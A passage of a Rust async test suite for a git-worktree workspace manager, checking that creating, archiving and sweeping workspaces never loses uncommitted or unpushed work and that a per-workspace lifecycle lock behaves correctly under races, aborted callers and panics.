    std::fs::write(worktree.join("precious.txt"), "mine").unwrap();

    let err = setup
        .workspaces
        .create(remote.project, "main", "fix")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::BranchExists(b) if b == "fix"),
        "{err}"
    );
    assert_eq!(
        std::fs::read_to_string(worktree.join("precious.txt")).unwrap(),
        "mine"
    );
    let clone = setup.clone_of(remote.project);
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(worktrees.contains(&format!("/{first}\n")), "{worktrees}");
    let branches = git(
        &clone,
        &["for-each-ref", "--format=%(refname)", "refs/heads/"],
    );
    assert!(
        !branches.lines().any(|b| b == "refs/heads/fix"),
        "{branches}"
    );
    assert!(!setup.record(first).unwrap().deleted);

    // With the folder gone too, git still has the worktree registered: still refused.
    std::fs::remove_dir_all(&worktree).unwrap();
    let err = setup
        .workspaces
        .create(remote.project, "main", "fix")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::BranchExists(b) if b == "fix"),
        "{err}"
    );
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(worktrees.contains(&format!("/{first}\n")), "{worktrees}");
}

#[tokio::test]
async fn a_name_the_disk_reads_as_another_never_touches_its_work() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    // The same word, composed and decomposed: every character a letter, so safe_branch keeps
    // both as they are. A disk that ignores the difference, as macOS does, reads both as one
    // folder.
    let composed = "\u{d55c}\u{ae00}";
    let decomposed = "\u{1112}\u{1161}\u{11ab}\u{1100}\u{1173}\u{11af}";
    assert_eq!(safe_branch(composed), composed);
    assert_eq!(safe_branch(decomposed), decomposed);
    let first = setup.create(&remote, "main", composed).await;
    let worktree = setup.worktree(remote.project, composed);
    std::fs::write(worktree.join("precious.txt"), "mine").unwrap();
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "first work"],
    );

    let second = setup
        .workspaces
        .create(remote.project, "main", decomposed)
        .await;
    if cfg!(target_os = "macos") {
        assert!(
            matches!(&second, Err(WorkspaceError::BranchExists(_))),
            "{second:?}"
        );
        let records = setup.store.lock().unwrap().since(setup.me, 0).unwrap();
        assert_eq!(records.len(), 1, "{records:?}");
    } else {
        second.unwrap();
    }

    assert_eq!(
        std::fs::read_to_string(worktree.join("precious.txt")).unwrap(),
        "mine"
    );
    let clone = setup.clone_of(remote.project);
    let log = git(
        &clone,
        &[
            "log",
            "-1",
            "--format=%s",
            &format!("refs/heads/{composed}"),
            "--",
        ],
    );
    assert_eq!(log.trim(), "first work");
    assert!(!setup.record(first).unwrap().deleted);
}

#[tokio::test]
async fn a_worktree_removed_by_hand_keeps_its_detached_commits_through_a_failed_create() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "moved").await;
    let worktree = setup.worktree(remote.project, "moved");
    git(&worktree, &["checkout", "-q", "--detach"]);
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "only on its head"],
    );
    std::fs::remove_dir_all(&worktree).unwrap();

    // A create that fails takes back its own worktree and branch, and nothing of this one's.
    setup.store.lock().unwrap().refuse_writes(true);
    let err = setup
        .workspaces
        .create(remote.project, "main", "other")
        .await;
    setup.store.lock().unwrap().refuse_writes(false);
    assert!(matches!(err, Err(WorkspaceError::Store(_))), "{err:?}");

    // The commit only the removed worktree's HEAD held is still unpushed work.
    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(
        dirty.unpushed[0].ends_with(" only on its head"),
        "{dirty:?}"
    );

    setup.workspaces.archive(id, true).await.unwrap();
    let clone = setup.clone_of(remote.project);
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(!worktrees.contains("/moved\n"), "{worktrees}");
}

#[tokio::test]
async fn archiving_one_removed_worktree_leaves_the_others_entries() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let a = setup.create(&remote, "main", "a").await;
    let b = setup.create(&remote, "main", "b").await;
    let b_tree = setup.worktree(remote.project, "b");
    git(&b_tree, &["checkout", "-q", "--detach"]);
    git(
        &b_tree,
        &["commit", "-q", "--allow-empty", "-m", "only on b"],
    );
    std::fs::remove_dir_all(setup.worktree(remote.project, "a")).unwrap();
    std::fs::remove_dir_all(&b_tree).unwrap();

    setup.workspaces.archive(a, false).await.unwrap();
    let clone = setup.clone_of(remote.project);
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(worktrees.contains(&format!("/{b}\n")), "{worktrees}");
    let err = setup.workspaces.archive(b, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(dirty.unpushed[0].ends_with(" only on b"), "{dirty:?}");
}

#[tokio::test]
async fn a_worktree_whose_folders_and_entry_are_gone_still_archives() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let first = setup.create(&remote, "main", "first").await;
    let second = setup.create(&remote, "main", "second").await;
    // The whole project folder goes, so git cannot find either worktree by our spelling of its
    // path, which on macOS runs through the /tmp link.
    std::fs::remove_dir_all(
        setup
            .data
            .path()
            .join("worktrees")
            .join(remote.project.to_string()),
    )
    .unwrap();
    setup.workspaces.archive(first, false).await.unwrap();
    assert!(setup.record(first).unwrap().deleted);

    // And when git has forgotten it too, there is nothing left to remove.
    let clone = setup.clone_of(remote.project);
    git(&clone, &["worktree", "prune"]);
    setup.workspaces.archive(second, true).await.unwrap();
    assert!(setup.record(second).unwrap().deleted);
}

#[tokio::test]
async fn a_decomposed_name_keeps_its_detached_commits() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    // Every character a letter, so safe_branch keeps the decomposed form; git on macOS keeps
    // the composed one for the same folder.
    let name = "\u{1112}\u{1161}\u{11ab}";
    let id = setup.create(&remote, "main", name).await;
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    git(&worktree, &["checkout", "-q", "--detach"]);
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "detached"],
    );

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(dirty.unpushed[0].ends_with(" detached"), "{dirty:?}");
    assert!(worktree.exists());
}

#[tokio::test]
async fn a_workspace_whose_branch_was_renamed_or_deleted_still_checks_its_work() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "fix").await;
    let worktree = setup.worktree(remote.project, "fix");
    // Inside the workspace, its branch is renamed, as before opening a pull request.
    git(&worktree, &["branch", "-m", "fix", "fix-renamed"]);
    std::fs::write(worktree.join("loose.txt"), "mine").unwrap();
    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.uncommitted, ["loose.txt"]);

    // Or another branch is checked out and the workspace's own is deleted.
    std::fs::remove_file(worktree.join("loose.txt")).unwrap();
    git(&worktree, &["checkout", "-q", "-b", "elsewhere"]);
    git(&worktree, &["branch", "-q", "-D", "fix-renamed"]);
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "on elsewhere"],
    );
    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(dirty.unpushed[0].ends_with(" on elsewhere"), "{dirty:?}");

    // With no branch, no folder and no entry left, there is nothing to check.
    git(&worktree, &["push", "-q", "origin", "elsewhere"]);
    std::fs::remove_dir_all(&worktree).unwrap();
    git(&setup.clone_of(remote.project), &["worktree", "prune"]);
    setup.workspaces.archive(id, false).await.unwrap();
    assert!(setup.record(id).unwrap().deleted);
}

#[tokio::test]
async fn a_decomposed_name_removed_by_hand_keeps_its_detached_commits() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let name = "\u{1112}\u{1161}\u{11ab}";
    let id = setup.create(&remote, "main", name).await;
    // The record names the branch as git stores it, which on macOS is the composed form.
    let clone = setup.clone_of(remote.project);
    let branches = git(
        &clone,
        &[
            "for-each-ref",
            "--format=%(refname:lstrip=2)",
            "refs/heads/",
        ],
    );
    let branch = setup.body(id).branch;
    assert!(branches.lines().any(|b| b == branch), "{branches}");

    let worktree = setup.workspaces.worktree(id).await.unwrap();
    git(&worktree, &["checkout", "-q", "--detach"]);
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "detached"],
    );
    std::fs::remove_dir_all(&worktree).unwrap();

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(dirty.unpushed[0].ends_with(" detached"), "{dirty:?}");

    // Forced, git forgets the worktree, so its branch can be checked out again.
    setup.workspaces.archive(id, true).await.unwrap();
    let again = setup.data.path().join("again");
    git(
        &clone,
        &[
            "worktree",
            "add",
            "-q",
            "--",
            again.to_str().unwrap(),
            &branch,
        ],
    );
}

#[tokio::test]
async fn a_project_whose_repo_changed_is_fetched_from_the_new_repo() {
    let setup = Setup::new();
    let old = setup.project(&[("README.md", "old\n")]);
    old.push("only-old", &[("OLD.md", "old\n")]);
    let before = setup.create(&old, "main", "before").await;
    // A commit that only the old repo has.
    let before_tree = setup.worktree(old.project, "before");
    git(
        &before_tree,
        &["commit", "-q", "--allow-empty", "-m", "only in old"],
    );
    git(&before_tree, &["push", "-q", "origin", "before"]);
    let new = setup.project(&[("NEW.md", "new\n")]);
    {
        let mut store = setup.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        let project = settings
            .projects
            .iter_mut()
            .find(|p| p.id == old.project)
            .unwrap();
        project.repo = new.bare.to_string_lossy().into_owned();
        assert!(store.apply_settings(settings).unwrap());
    }

    // The first fetch after the move fails; the old repo's branches are gone all the same.
    let away = new.bare.with_extension("away");
    std::fs::rename(&new.bare, &away).unwrap();
    let err = setup
        .workspaces
        .create(old.project, "main", "after")
        .await
        .unwrap_err();
    assert!(
        matches!(
            &err,
            WorkspaceError::Git {
                command: "fetch",
                ..
            }
        ),
        "{err}"
    );
    std::fs::rename(&away, &new.bare).unwrap();

    setup.create(&old, "main", "after").await;
    assert!(setup.worktree(old.project, "after").join("NEW.md").exists());
    let clone = setup.clone_of(old.project);
    let url = git(&clone, &["config", "--get", "remote.origin.url"]);
    assert_eq!(url.trim(), new.bare.to_str().unwrap());

    // The old repo's branches no longer back a base or count as pushed.
    let err = setup
        .workspaces
        .create(old.project, "only-old", "stale")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::UnknownBase(b) if b == "only-old"),
        "{err}"
    );
    let err = setup.workspaces.archive(before, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert!(
        dirty.unpushed.iter().any(|c| c.ends_with(" only in old")),
        "{dirty:?}"
    );
}

#[tokio::test]
async fn an_archive_whose_last_write_fails_is_still_live_and_can_be_archived_again() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "kept").await;
    let worktree = setup.worktree(remote.project, "kept");

    // The store refuses every write.
    setup.store.lock().unwrap().refuse_writes(true);
    let err = setup.workspaces.archive(id, false).await;
    setup.store.lock().unwrap().refuse_writes(false);
    assert!(matches!(err, Err(WorkspaceError::Store(_))), "{err:?}");
    assert!(!setup.record(id).unwrap().deleted);
    assert!(!worktree.exists());

    let refused = setup.workspaces.archive(id, false).await;
    assert!(
        matches!(&refused, Err(WorkspaceError::Dirty(dirty)) if dirty.detached),
        "{refused:?}"
    );
    assert!(worktree.join("README.md").exists());
    assert!(!setup.record(id).unwrap().deleted);

    setup.workspaces.archive(id, true).await.unwrap();
    assert!(setup.record(id).unwrap().deleted);
    let clone = setup.clone_of(remote.project);
    let branches = git(
        &clone,
        &["for-each-ref", "--format=%(refname)", "refs/heads/"],
    );
    assert!(
        branches.lines().any(|b| b == "refs/heads/kept"),
        "{branches}"
    );
}

#[tokio::test]
async fn a_workspace_another_machine_owns_is_not_this_machines() {
    let setup = Setup::new();
    let peer = MachineId::random();
    let id = WorkspaceId::random();
    let record = AnyRecord::Workspace(Record {
        owner: peer,
        version: 1,
        deleted: false,
        body: Workspace {
            id,
            project: ProjectId::random(),
            name: "theirs".into(),
            branch: "theirs".into(),
            base: "main".into(),
            setup: None,
        },
    });
    setup.store.lock().unwrap().apply(&record, peer).unwrap();

    let err = setup.workspaces.worktree(id).await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Unknown(w) if w == id),
        "{err}"
    );
    let err = setup.workspaces.archive(id, true).await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Unknown(w) if w == id),
        "{err}"
    );
}

#[tokio::test]
async fn an_archive_stopped_by_a_terminal_that_will_not_close_keeps_the_workspace() {
    use std::io::{Read as _, Write as _};
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "stuck").await;
    let worktree = setup.worktree(remote.project, "stuck");
    let first = setup.sleeper(id, &worktree).await;
    let second = setup.sleeper(id, &worktree).await;

    // The second terminal's holder refuses to close, once.
    let dir = setup.data.path().join("terminals");
    let socket = dir.join(format!("{second}.sock"));
    let real = dir.join(format!("{second}-real.sock"));
    let paused = HolderStopped::of(second);
    std::fs::rename(&socket, &real).unwrap();
    let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
    let stand_in = std::thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let mut request = [0u8; 64];
        let _ = stream.read(&mut request).unwrap();
        stream
            .write_all(&foundry_holder::protocol::Reply::Refused("busy".into()).encode())
            .unwrap();
    });

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    stand_in.join().unwrap();
    assert!(
        matches!(&err, WorkspaceError::Terminal(TerminalError::Refused { id, .. }) if *id == second),
        "{err}"
    );
    assert!(!setup.record(id).unwrap().deleted);
    assert!(worktree.exists());
    let closed: HashMap<_, _> = setup
        .terminals_of(id)
        .into_iter()
        .map(|t| (t.body.id, t.deleted))
        .collect();
    assert_eq!(closed, HashMap::from([(first, true), (second, false)]));

    // Once it answers again, the archive goes through.
    std::fs::remove_file(&socket).unwrap();
    std::fs::rename(&real, &socket).unwrap();
    drop(paused);
    setup.workspaces.archive(id, false).await.unwrap();
    assert!(setup.record(id).unwrap().deleted);
    assert!(!worktree.exists());
    assert!(setup.terminals_of(id).iter().all(|t| t.deleted));
}

// --- the lifecycle lock ---

/// Starts a terminal whose child sleeps in workspace `id` through [`Workspaces::start_in`].
async fn start_sleeper(
    workspaces: &Workspaces,
    id: WorkspaceId,
) -> Result<TerminalId, WorkspaceError> {
    let terminals = workspaces.inner.terminals.clone();
    workspaces
        .start_in(id, move |worktree| async move {
            let argv = ["/bin/sh", "-c", "sleep 3127"].map(String::from);
            Ok(terminals.start(id, &worktree, &argv, &[]).await?)
        })
        .await
}

#[tokio::test]
async fn a_start_racing_an_archive_leaves_no_live_terminal_in_the_archived_workspace() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let (mut ran_before, mut found_gone) = (0, 0);
    for round in 0..10 {
        let id = setup
            .create(&remote, "main", &format!("race {round}"))
            .await;
        // Each is polled, and so queues for the lock, in the order given: odd rounds put the
        // archive first, so starts wait behind it as well as ahead of it.
        let archive = setup.workspaces.archive(id, true);
        let (a, b, archived) = if round % 2 == 0 {
            tokio::join!(
                start_sleeper(&setup.workspaces, id),
                start_sleeper(&setup.workspaces, id),
                archive,
            )
        } else {
            let (archived, a, b) = tokio::join!(
                archive,
                start_sleeper(&setup.workspaces, id),
                start_sleeper(&setup.workspaces, id),
            );
            (a, b, archived)
        };
        archived.unwrap_or_else(|e| panic!("round {round}: {e}"));
        for started in [a, b] {
            match started {
                Ok(_) => ran_before += 1,
                Err(WorkspaceError::Unknown(w)) if w == id => found_gone += 1,
                other => panic!("round {round}: {other:?}"),
            }
        }
        let live: Vec<_> = setup
            .terminals_of(id)
            .into_iter()
            .filter(|t| !t.deleted && t.body.state != TerminalState::Exited)
            .map(|t| t.body.id)
            .collect();
        assert!(
            live.is_empty(),
            "round {round}: terminals {live:?} are live in an archived workspace"
        );
    }
    assert!(
        ran_before > 0 && found_gone > 0,
        "starts ran before the archive {ran_before} times and found it gone {found_gone} times"
    );
}

#[tokio::test]
async fn a_start_in_an_archived_workspace_is_refused_and_starts_nothing() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "gone").await;
    setup.workspaces.archive(id, false).await.unwrap();
    let started = start_sleeper(&setup.workspaces, id).await;
    assert!(
        matches!(started, Err(WorkspaceError::Unknown(w)) if w == id),
        "{started:?}"
    );
    assert!(setup.terminals_of(id).is_empty());
}

#[tokio::test]
async fn an_archive_waits_for_a_start_whose_caller_hung_up() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "held").await;
    let (release, released) = tokio::sync::oneshot::channel::<()>();
    let (holding, held) = tokio::sync::oneshot::channel::<PathBuf>();
    let caller = {
        let workspaces = Workspaces {
            inner: setup.workspaces.inner.clone(),
        };
        tokio::spawn(async move {
            workspaces
                .start_in(id, move |worktree| async move {
                    let _ = holding.send(worktree);
                    let _ = released.await;
                    Ok::<_, WorkspaceError>(())
                })
                .await
        })
    };
    let worktree = tokio::time::timeout(WAIT, held)
        .await
        .expect("the start takes the lock in time")
        .expect("the start runs");
    assert_eq!(worktree, setup.worktree(remote.project, "held"));
    caller.abort();
    let _ = caller.await;

    let archive = setup.workspaces.archive(id, false);
    tokio::pin!(archive);
    assert!(
        tokio::time::timeout(Duration::from_millis(500), &mut archive)
            .await
            .is_err(),
        "the archive ran while a start still held the workspace"
    );
    assert!(worktree.exists());
    release.send(()).unwrap();
    tokio::time::timeout(WAIT, archive)
        .await
        .expect("the archive runs once the start ends")
        .unwrap();
    assert!(!worktree.exists());
}

/// Runs `work` on `workspace` under its lifecycle lock, from a caller that hangs up (is
/// aborted) once the work has the lock. The work runs until `release` is sent.
async fn hung_up_holding(
    workspaces: &Workspaces,
    workspace: WorkspaceId,
) -> tokio::sync::oneshot::Sender<()> {
    let (release, released) = tokio::sync::oneshot::channel::<()>();
    let (holding, held) = tokio::sync::oneshot::channel::<()>();
    let caller = tokio::spawn({
        let workspaces = Workspaces {
            inner: workspaces.inner.clone(),
        };
        async move {
            let work = async move {
                let _ = holding.send(());
                let _ = released.await;
                Ok::<_, WorkspaceError>(())
            };
            let _ = workspaces.locked(workspace, work).await;
        }
    });
    tokio::time::timeout(WAIT, held)
        .await
        .expect("the work takes the lock in time")
        .expect("the work runs");
    caller.abort();
    let _ = caller.await;
    release
}

/// Work that does nothing, for [`Workspaces::locked`].
async fn nothing() -> Result<(), WorkspaceError> {
    Ok(())
}

#[tokio::test]
async fn a_caller_hanging_up_leaves_its_workspace_held_until_the_work_ends() {
    let setup = Setup::new();
    let workspace = WorkspaceId::random();
    let release = hung_up_holding(&setup.workspaces, workspace).await;
    let next = setup.workspaces.locked(workspace, nothing());
    tokio::pin!(next);
    assert!(
        tokio::time::timeout(Duration::from_millis(500), &mut next)
            .await
            .is_err(),
        "a second piece of work on the workspace ran while the first still held it"
    );
    release.send(()).unwrap();
    let ran = tokio::time::timeout(WAIT, next)
        .await
        .expect("the second piece of work runs once the first ends");
    assert!(ran.is_ok());
}

#[tokio::test]
async fn work_on_one_workspace_does_not_wait_for_another() {
    let setup = Setup::new();
    let release = hung_up_holding(&setup.workspaces, WorkspaceId::random()).await;
    let ran = tokio::time::timeout(
        WAIT,
        setup.workspaces.locked(WorkspaceId::random(), nothing()),
    )
    .await
    .expect("work on another workspace does not wait");
    assert!(ran.is_ok());
    release.send(()).unwrap();
    // Once nothing holds or waits for a workspace, its lock is forgotten.
    tokio::time::timeout(WAIT, async {
        while !lock(&setup.workspaces.inner.lifecycle).is_empty() {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("every lock no one holds is forgotten");
}

#[tokio::test]
async fn work_queued_behind_finished_work_still_holds_the_workspace() {
    let setup = Setup::new();
    let workspace = WorkspaceId::random();
    let release_first = hung_up_holding(&setup.workspaces, workspace).await;
    let (release_second, second_released) = tokio::sync::oneshot::channel::<()>();
    let (second_holding, second_held) = tokio::sync::oneshot::channel::<()>();
    let second = tokio::spawn({
        let workspaces = Workspaces {
            inner: setup.workspaces.inner.clone(),
        };
        async move {
            let work = async move {
                let _ = second_holding.send(());
                let _ = second_released.await;
                Ok::<_, WorkspaceError>(())
            };
            workspaces.locked(workspace, work).await.is_ok()
        }
    });
    // The second is queued (the map's clone, then two for each of the first and the second)
    // before the first ends and hands it the lock.
    tokio::time::timeout(WAIT, async {
        while lock(&setup.workspaces.inner.lifecycle)
            .get(&workspace)
            .map(Arc::strong_count)
            != Some(5)
        {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the second piece of work queues in time");
    release_first.send(()).unwrap();
    tokio::time::timeout(WAIT, second_held)
        .await
        .expect("the second piece of work takes the lock in time")
        .unwrap();
    let third = setup.workspaces.locked(workspace, nothing());
    tokio::pin!(third);
    assert!(
        tokio::time::timeout(Duration::from_millis(500), &mut third)
            .await
            .is_err(),
        "a third piece of work ran while the second held the workspace"
    );
    release_second.send(()).unwrap();
    assert!(second.await.unwrap());
    let ran = tokio::time::timeout(WAIT, third)
        .await
        .expect("the third piece of work runs once the second ends");
    assert!(ran.is_ok());
}

#[tokio::test]
async fn work_that_panics_leaves_its_workspace_free_and_forgotten() {
    let setup = Setup::new();
    let workspace = WorkspaceId::random();
    let work = async { panic!("the work fails") };
    let failed: Result<(), WorkspaceError> = setup.workspaces.locked(workspace, work).await;
    assert!(
        matches!(&failed, Err(WorkspaceError::Interrupted(e)) if e.is_panic()),
        "{failed:?}"
    );
    assert!(
        lock(&setup.workspaces.inner.lifecycle).is_empty(),
        "the lock of work that panicked is still in the map"
    );
    let ran = tokio::time::timeout(WAIT, setup.workspaces.locked(workspace, nothing()))
        .await
        .expect("the workspace is free after a panic");
    assert!(ran.is_ok());
}

impl Setup {
    /// What a create that died after `git worktree add` and before its record leaves: a branch
    /// `branch` at `main` and its worktree, with no workspace record.
    async fn leftover(&self, remote: &Remote, branch: &str) -> PathBuf {
        let repo = remote.bare.to_string_lossy().into_owned();
        let clone = self
            .workspaces
            .inner
            .clone_for(remote.project, &repo)
            .await
            .unwrap();
        git(&clone, &["fetch", "-q", "origin"]);
        git(
            &clone,
            &[
                "branch",
                "-q",
                "--no-track",
                branch,
                "refs/remotes/origin/main",
            ],
        );
        let worktree = self.worktree(remote.project, branch);
        git(
            &clone,
            &[
                "worktree",
                "add",
                "-q",
                "--",
                worktree.to_str().unwrap(),
                branch,
            ],
        );
        worktree
    }

    /// The worktrees git lists for the project's clone.
    fn listed(&self, project: ProjectId) -> String {
        git(
            &self.clone_of(project),
            &["worktree", "list", "--porcelain"],
        )
    }

    /// The commit `refs/heads/<branch>` names in the project's clone.
    fn branch_at(&self, project: ProjectId, branch: &str) -> String {
        let reference = format!("refs/heads/{branch}");
        git(
            &self.clone_of(project),
            &["rev-parse", "--verify", &reference],
        )
    }
}

#[tokio::test]
async fn sweep_removes_a_leftover_worktree_with_no_work_and_keeps_its_branch() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let worktree = setup.leftover(&remote, "crashed").await;
    let start = setup.branch_at(remote.project, "crashed");

    setup.workspaces.sweep().await.unwrap();

    assert!(!worktree.exists());
    assert!(
        !setup.listed(remote.project).contains("/crashed\n"),
        "{}",
        setup.listed(remote.project)
    );
    assert_eq!(setup.branch_at(remote.project, "crashed"), start);
}

#[tokio::test]
async fn sweep_keeps_a_leftover_with_an_uncommitted_file_and_logs_its_path_and_the_file() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let worktree = setup.leftover(&remote, "half-done").await;
    std::fs::write(worktree.join("draft.txt"), "mine").unwrap();
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert_eq!(
        std::fs::read_to_string(worktree.join("draft.txt")).unwrap(),
        "mine"
    );
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains("draft.txt"))
        .unwrap_or_else(|| panic!("no line names draft.txt: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(
        line.contains(&format!("{}/half-done", remote.project)),
        "{line}"
    );
}

#[tokio::test]
async fn sweep_keeps_a_leftover_with_an_unpushed_commit_on_its_branch_or_a_detached_head() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let ahead = setup.leftover(&remote, "ahead").await;
    git(
        &ahead,
        &["commit", "-q", "--allow-empty", "-m", "only here"],
    );
    let detached = setup.leftover(&remote, "detached").await;
    git(&detached, &["checkout", "-q", "--detach"]);
    git(
        &detached,
        &["commit", "-q", "--allow-empty", "-m", "off the branch"],
    );
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert!(ahead.exists());
    assert!(detached.exists());
    let text = logs.text();
    for unpushed in ["only here", "off the branch"] {
        assert!(text.contains(unpushed), "{text}");
    }
}

#[tokio::test]
async fn sweep_leaves_a_live_workspace_and_counts_an_archived_record_as_none() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let live = setup.create(&remote, "main", "live").await;
    let live_worktree = setup.worktree(remote.project, "live");
    let archived = setup.create(&remote, "main", "archived").await;
    let archived_worktree = setup.worktree(remote.project, "archived");
    // The record says archived, but the worktree is still there.
    let body = setup.body(archived);
    setup.workspaces.inner.write(body, true).await.unwrap();

    setup.workspaces.sweep().await.unwrap();

    assert!(live_worktree.exists());
    assert!(!setup.record(live).unwrap().deleted);
    assert_eq!(
        setup.workspaces.worktree(live).await.unwrap(),
        live_worktree
    );
    assert!(!archived_worktree.exists());
    setup.branch_at(remote.project, "archived");
}

#[tokio::test]
async fn sweep_leaves_a_live_workspace_whose_branch_was_renamed() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    // Every character a letter, so safe_branch keeps the decomposed form; git on macOS keeps
    // the composed one for the same folder. Renamed, the branch no longer matches the record.
    let name = "\u{1112}\u{1161}\u{11ab}";
    let id = setup.create(&remote, "main", name).await;
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    git(&worktree, &["branch", "-m", "renamed"]);
    let other = setup.create(&remote, "main", "Fix").await;
    let other_worktree = setup.workspaces.worktree(other).await.unwrap();
    git(&other_worktree, &["branch", "-m", "renamed-too"]);

    setup.workspaces.sweep().await.unwrap();

    assert!(worktree.exists());
    assert!(other_worktree.exists());
}

#[tokio::test]
async fn sweep_never_touches_a_branch_with_no_worktree() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "kept").await;
    let worktree = setup.worktree(remote.project, "kept");
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "unpushed"],
    );
    setup.workspaces.archive(id, true).await.unwrap();
    let kept = setup.branch_at(remote.project, "kept");

    setup.workspaces.sweep().await.unwrap();

    assert_eq!(setup.branch_at(remote.project, "kept"), kept);
}

#[tokio::test]
async fn sweep_with_no_clones_or_a_clone_with_no_worktrees_does_nothing() {
    let setup = Setup::new();
    setup.workspaces.sweep().await.unwrap();
    assert!(!setup.clones().exists());

    let remote = setup.project(&[("README.md", "hello\n")]);
    let repo = remote.bare.to_string_lossy().into_owned();
    let clone = setup
        .workspaces
        .inner
        .clone_for(remote.project, &repo)
        .await
        .unwrap();
    // A clone stopped half way, and a folder that is not a clone, are passed over.
    std::fs::create_dir_all(
        setup
            .clones()
            .join(format!("{}.partial", ProjectId::random())),
    )
    .unwrap();
    std::fs::create_dir_all(setup.clones().join("not-a-project.git")).unwrap();
    let before = names_in(&setup.clones());

    setup.workspaces.sweep().await.unwrap();

    assert!(clone.exists());
    assert_eq!(names_in(&setup.clones()), before);
}

#[tokio::test]
async fn sweep_forgets_a_leftover_whose_folder_is_gone_only_when_its_head_is_pushed() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let pushed = setup.leftover(&remote, "pushed-gone").await;
    std::fs::remove_dir_all(&pushed).unwrap();
    let unpushed = setup.leftover(&remote, "unpushed-gone").await;
    git(&unpushed, &["checkout", "-q", "--detach"]);
    git(
        &unpushed,
        &["commit", "-q", "--allow-empty", "-m", "only on the head"],
    );
    std::fs::remove_dir_all(&unpushed).unwrap();
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    let listed = setup.listed(remote.project);
    assert!(!listed.contains("/pushed-gone\n"), "{listed}");
    assert!(listed.contains("/unpushed-gone\n"), "{listed}");
    setup.branch_at(remote.project, "pushed-gone");
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains("unpushed-gone"))
        .unwrap_or_else(|| panic!("no line names unpushed-gone: {text}"));
    assert!(line.contains("only on the head"), "{line}");
}

impl Setup {
    /// This machine's workspaces as another daemon would see them: on the same data directory
    /// and terminals, as machine `me`, with `store`.
    fn workspaces_as(&self, me: MachineId, store: Arc<Mutex<Store>>) -> Workspaces {
